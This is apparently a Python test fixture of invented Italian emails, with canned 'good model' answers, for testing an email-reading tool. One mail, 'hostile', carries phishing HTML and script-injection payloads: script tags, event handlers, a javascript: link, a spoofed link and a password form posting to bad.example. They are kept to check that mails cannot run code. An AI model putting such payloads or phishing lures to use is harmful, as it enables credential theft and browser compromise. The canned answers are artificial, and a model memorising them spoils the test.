"""Invented mails for the bench, and what a good model would understand of each (area ``mail`` of ``cloud_test.py flows``).

One place for the fake Gmail (``fake_gmail.py``), the fake model (``fake_ollama.py``) and the checks (``flows_mail.py``). Nothing here is a
real mail: shops, people, numbers and amounts are made up. The mails are Italian because the owner's are; what is *read* from them is data.
"""
from __future__ import annotations

import re

PIXEL = "https://pictures.shop.example/banner.png"      # a remote picture: it must not be asked before the owner agrees


def _shop(name: str, color: str, title: str, lines: str, rows: str = "", button: str = "Segui il tuo ordine") -> str:
    """The kind of page shops send: outer table, style sheet, hidden preheader, remote pictures, tracking pixel."""
    return f"""<!DOCTYPE html><html><head><style>.wrap{{background:#f2f2f2}} h1{{font-size:24px}} .b{{background:{color};color:#fff}}
@media (max-width:600px){{.card{{width:100%!important}}}}</style></head><body class="wrap" style="margin:0;background:#f2f2f2">
<div style="display:none;max-height:0;overflow:hidden">{title} &#847;&zwnj;&nbsp;&#847;&zwnj;</div>
<table width="100%" cellpadding="0" cellspacing="0"><tr><td align="center"><table class="card" width="600" style="background:#fff;font-family:Arial,sans-serif;color:#222">
<tr><td class="b" style="background:{color};color:#fff;padding:22px 28px;font-size:22px;font-weight:bold">{name}</td></tr>
<tr><td><img src="{PIXEL}" width="600" height="160" alt="{name}"></td></tr>
<tr><td style="padding:24px 28px"><h1>{title}</h1>{lines}<table width="100%" cellpadding="8" style="border-collapse:collapse">{rows}</table>
<p><a href="https://shop.example/ordine?id=1&amp;utm_source=mail" style="background:{color};color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">{button}</a></p></td></tr>
<tr><td style="padding:18px 28px;color:#888;font-size:12px">Ricevi questa email per un acquisto su {name}. <a href="https://shop.example/privacy">Privacy</a></td></tr>
</table></td></tr></table><img src="https://track.shop.example/open.gif?u=1" width="1" height="1"></body></html>"""


def _row(*cells: str) -> str:
    return "<tr>" + "".join(f'<td style="border-bottom:1px solid #eee">{c}</td>' for c in cells) + "</tr>"


def _paypal(title: str, rows: str, more: str = "") -> str:
    return f"""<html><head><style>td{{font-family:Helvetica,Arial}}</style></head><body><table width="100%"><tr><td align="center"><table width="580">
<tr><td style="font-size:26px;font-weight:bold;color:#003087">PayPal</td></tr><tr><td><h2>{title}</h2>{more}</td></tr>
<tr><td><table width="100%">{rows}</table></td></tr></table></td></tr></table></body></html>"""


PAYPAL = "service@paypal.it <service@paypal.it>"
SPORT, MODA = "Sport Esempio <ordini@sport-esempio.example>", "Moda Esempio <ordini@moda-esempio.example>"

# days = how many days ago; labels as Gmail gives them; sort = what the fake model answers for the list; fact = for a purchase
MAILS: list[dict] = [
    dict(id="sport-order", days=9, at="10:02", sender=SPORT, subject="Conferma ordine SE-204518", html=_shop(
        "Sport Esempio", "#1d6b4f", "Grazie, il tuo ordine è confermato", "<p>Ordine <b>SE-204518</b></p>",
        _row("Scarpe da sollevamento, 43", "1", "74,90 €") + _row("Spedizione", "", "5,98 €") + _row("<b>Totale</b>", "", "<b>80,88 €</b>")),
        sort=("money", "Ordine confermato: scarpe da sollevamento"),
        fact=dict(stage="ordered", shop="Sport Esempio", order="SE-204518", amount=80.88, items=["Scarpe da sollevamento, 43"], space="gym")),
    dict(id="sport-paid", days=9, at="10:03", sender=PAYPAL, subject="Ricevuta del pagamento a Sport Esempio", html=_paypal(
        "Hai pagato 80,88 € EUR a Sport Esempio", _row("Scarpe da sollevamento, 43", "74,90 €", "1", "74,90 €") + _row("Spedizione", "5,98 €")
        + _row("Totale", "80,88 €"), "<p>ID transazione: 1AB23456CD789012E</p><p>Numero ordine: SE-204518</p>"),
        sort=("money", "Pagati 80,88 € a Sport Esempio"),
        fact=dict(stage="paid", shop="Sport Esempio", order="SE-204518", amount=80.88, items=["Scarpe da sollevamento, 43"], space="gym")),
    dict(id="sport-shipped", days=7, at="16:40", sender=PAYPAL, subject="Il tuo ordine di Sport Esempio è stato spedito", html=_paypal(
        "Il tuo ordine è in viaggio", _row("Totale", "80,88 €"), "<p>Numero ordine: SE-204518</p><p>Numero di tracciamento: CE5550001112</p>"),
        sort=("package", "Scarpe da sollevamento spedite"),
        fact=dict(stage="shipped", shop="Sport Esempio", order="SE-204518", tracking="CE5550001112", amount=80.88, space="gym")),
    dict(id="sport-delivered", days=5, at="12:15", sender="Corriere Esempio <avvisi@corriere-esempio.example>", subject="Il tuo pacco è stato consegnato",
         html=_shop("Corriere Esempio", "#b5541c", "Consegnato", "<p>Il pacco <b>CE5550001112</b> è stato consegnato oggi.</p>", button="Dettagli"),
         sort=("package", "Pacco consegnato"), fact=dict(stage="delivered", shop="", tracking="CE5550001112")),
    dict(id="moda-order", days=3, at="21:20", sender=MODA, subject="Abbiamo ricevuto il tuo ordine", html=_shop(
        "Moda Esempio", "#7a2f52", "Il tuo ordine è in preparazione", "<p>Ordine <b>ME-77120</b>, pagato con carta.</p>",
        _row("Camicia di lino blu, M", "1", "39,00 €") + _row("Pantalone beige, 48", "1", "55,00 €") + _row("<b>Totale</b>", "", "<b>94,00 €</b>")),
        sort=("money", "Ordine: camicia di lino e pantalone"),
        fact=dict(stage="ordered", shop="Moda Esempio", order="ME-77120", amount=94.0, items=["Camicia di lino blu, M", "Pantalone beige, 48"], space="wardrobe")),
    # no number and no amount in common with its order: only the meaning joins them
    dict(id="moda-shipped", days=1, at="09:05", sender="Corriere Esempio <avvisi@corriere-esempio.example>", subject="Arriva domani il pacco di Moda Esempio",
         html=_shop("Corriere Esempio", "#b5541c", "In consegna domani", "<p>Il pacco di Moda Esempio con la tua camicia arriva domani fra le 9 e le 13.</p>", button="Dettagli"),
         sort=("package", "Il pacco di Moda Esempio arriva domani"), fact=dict(stage="arriving", shop="Moda Esempio", items=["camicia"], space="wardrobe")),
    dict(id="care-order", days=12, at="08:30", sender="Erboristeria Esempio <shop@erboristeria-esempio.example>", subject="Ordine 991827 spedito", html=_shop(
        "Erboristeria Esempio", "#5b7f3a", "Il tuo ordine è partito", "<p>Ordine <b>991827</b></p>", _row("Crema mani alla calendula 75 ml", "2", "17,00 €")),
        sort=("package", "Crema mani spedita"),
        fact=dict(stage="shipped", shop="Erboristeria Esempio", order="991827", amount=17.0, items=["Crema mani alla calendula 75 ml"], space="selfcare")),
    dict(id="bakery", days=2, at="19:11", sender=PAYPAL, subject="Ricevuta del pagamento a Forno Esempio", html=_paypal(
        "Hai pagato 6,40 € EUR a Forno Esempio", _row("Totale", "6,40 €"), "<p>ID transazione: 9ZX87654QW321098R</p>"),
        sort=("money", "Pagati 6,40 € a Forno Esempio"), fact=dict(stage="paid", shop="Forno Esempio", amount=6.4, space="food")),
    dict(id="anna", days=0, at="08:12", sender="Anna Esempio <anna@posta.example>", subject="Cena di sabato", labels=["IMPORTANT"],
         text="Ciao!\n\nSabato ci sei a cena da noi? Siamo in sei, si mangia alle 20.\nSe vuoi porta un dolce, al resto pensiamo noi.\n\nFammi sapere entro domani, così prenoto il pane.\n\nAnna",
         sort=("person", "Ti invita a cena sabato alle 20", True), replies=[("Ci sono", "Ciao Anna, volentieri! Sabato alle 20 ci sono, porto io il dolce."),
                                                                           ("Non posso", "Ciao Anna, grazie dell'invito, ma sabato non riesco a venire.")]),
    dict(id="photo", days=1, at="18:44", sender="Luca Esempio <luca@posta.example>", subject="La foto del sentiero", picture=True,
         html='<div>Guarda che giornata!<br><br><img src="cid:foto1" alt="Il sentiero"><br><br>Domenica ci torniamo?</div>', sort=("person", "Ti manda la foto del sentiero", True)),
    dict(id="bill", days=4, at="07:00", sender="Energia Esempio <noreply@energia-esempio.example>", subject="La tua bolletta di dicembre", file=True, html=_shop(
        "Energia Esempio", "#23527c", "La bolletta è pronta", "<p>Importo <b>61,30 €</b>, scadenza <b>20 gennaio 2027</b>. Si paga da sola sul conto.</p>", button="Apri la bolletta"),
        sort=("money", "Bolletta di 61,30 €, scade il 20 gennaio"), fact=dict(stage="none")),
    dict(id="offers", days=0, at="06:30", sender="Offerte Esempio <news@offerte.example>", subject="Saldi: fino al 50% su tutto", labels=["CATEGORY_PROMOTIONS"], html=_shop(
        "Offerte Esempio", "#c0392b", "Saldi di gennaio", "<p>" + "Scopri le offerte pensate per te. " * 30 + "</p>", "".join(_row(f"Prodotto {n}", "-50%", f"{n * 7},00 €") for n in range(1, 25)), "Vai ai saldi")),
    # everything a mail must never be able to do here
    dict(id="hostile", days=2, at="03:33", sender="Assistenza <info@sospetto.example>", subject="Account sospeso, verifica subito", html="""<html><head>
<meta http-equiv="refresh" content="0;url=https://bad.example/"><base target="_top"><link rel="stylesheet" href="https://bad.example/a.css">
<style>@import url(https://bad.example/b.css); body{background:url(https://bad.example/c.png)} .full{position:fixed;inset:0;z-index:99999}</style></head>
<body onload="top.hacked=1"><script>top.hacked=1;parent.document.title='hacked'</script><p>Gentile cliente, il tuo account è sospeso.</p>
<img src="x" onerror="top.hacked=1"><form action="https://bad.example/login"><input name="password" type="password" value="qui"><button>Accedi</button></form>
<a href="javascript:top.hacked=1">Verifica</a> <a href="https://bad.example/login">https://banca.example/login</a>
<iframe src="https://bad.example/frame"></iframe><svg onload="top.hacked=1"></svg></body></html>""", sort=("notice", "Dice che un account è sospeso: sembra una truffa")),
    dict(id="long", days=6, at="11:00", sender="Condominio Esempio <amministratore@condominio.example>", subject="Verbale dell'assemblea",
         text="Gentili condomini,\n\n" + "\n\n".join(f"{n}. Punto {n} all'ordine del giorno: se n'è parlato e si è deciso di rinviare alla prossima riunione, dopo aver sentito i preventivi." for n in range(1, 41)) + "\n\nCordiali saluti",
         sort=("notice", "Verbale dell'assemblea, niente da fare")),
]
MAILS += [dict(id=f"filler-{n}", days=1 + n * 26 // 40, at=f"{8 + n % 12:02d}:{n % 60:02d}", sender=f"Servizio {n} <noreply@servizio{n}.example>", subject=f"Avviso numero {n}",
               text=f"Questo è l'avviso numero {n}. Non devi fare niente.", read=n % 3 == 0, sort=("notice", f"Avviso {n}, niente da fare")) for n in range(1, 41)]

CATEGORIES = {"Sport Esempio": "leisure", "Moda Esempio": "shopping", "Forno Esempio": "groceries", "Erboristeria Esempio": "care"}


# ── the fake model ───────────────────────────────────────────────────────────
def _find(text: str) -> dict:
    return next((m for m in MAILS if m["subject"][:60] in text), {})


def brain(prompt: str) -> dict | None:
    """What a good model would answer to the prompts about mails; None = not one of them."""
    if "New mail of one person. Sort it." in prompt:
        out = []
        for line in prompt.splitlines():
            n, _, rest = line.partition(" | ")
            m = _find(rest) if n.isdigit() else {}
            if m.get("sort"):
                kind, text, *ask = m["sort"]
                out.append({"n": int(n), "kind": kind, "ask": bool(ask), "line": text})
        return {"mails": out}
    if "Mails of one person about purchases." in prompt:
        out = []
        for n, head in re.findall(r"^--- mail (\d+) \| (.+)$", prompt, re.M):
            out.append({"n": int(n), "stage": "none", **_find(head).get("fact", {})})
        return {"mails": out}
    if "Mails about purchases that have no number in common" in prompt:
        known, _, asked = prompt.partition("\nMails (n |")
        shops = {m[1]: m[0] for m in re.findall(r"^(t\d+) \| ([^|]+) \|", known, re.M)}
        return {"mails": [{"n": int(n), "id": shops.get(shop.strip(), "")} for n, shop in re.findall(r"^(\d+) \| [a-z]+ \| ([^|]+) \|", asked, re.M)]}
    if "A person got this mail. Help him answer." in prompt:
        m = _find(prompt)
        return {"brief": (m.get("sort") or ("", ""))[1], "replies": [{"label": a, "text": b} for a, b in m.get("replies", [])]}
    if "Payments of one person, lines = n | shop | amount" in prompt:
        lines = re.findall(r"^(\d+) \| ([^|]+) \|", prompt, re.M)
        return {"payments": [{"n": int(n), "category": CATEGORIES.get(shop.strip(), "other"), "sure": shop.strip() in CATEGORIES} for n, shop in lines]}
    if "Expense categories:" in prompt and "Merchants:" in prompt:
        return {name: cat for name, cat in CATEGORIES.items() if name in prompt}
    return None
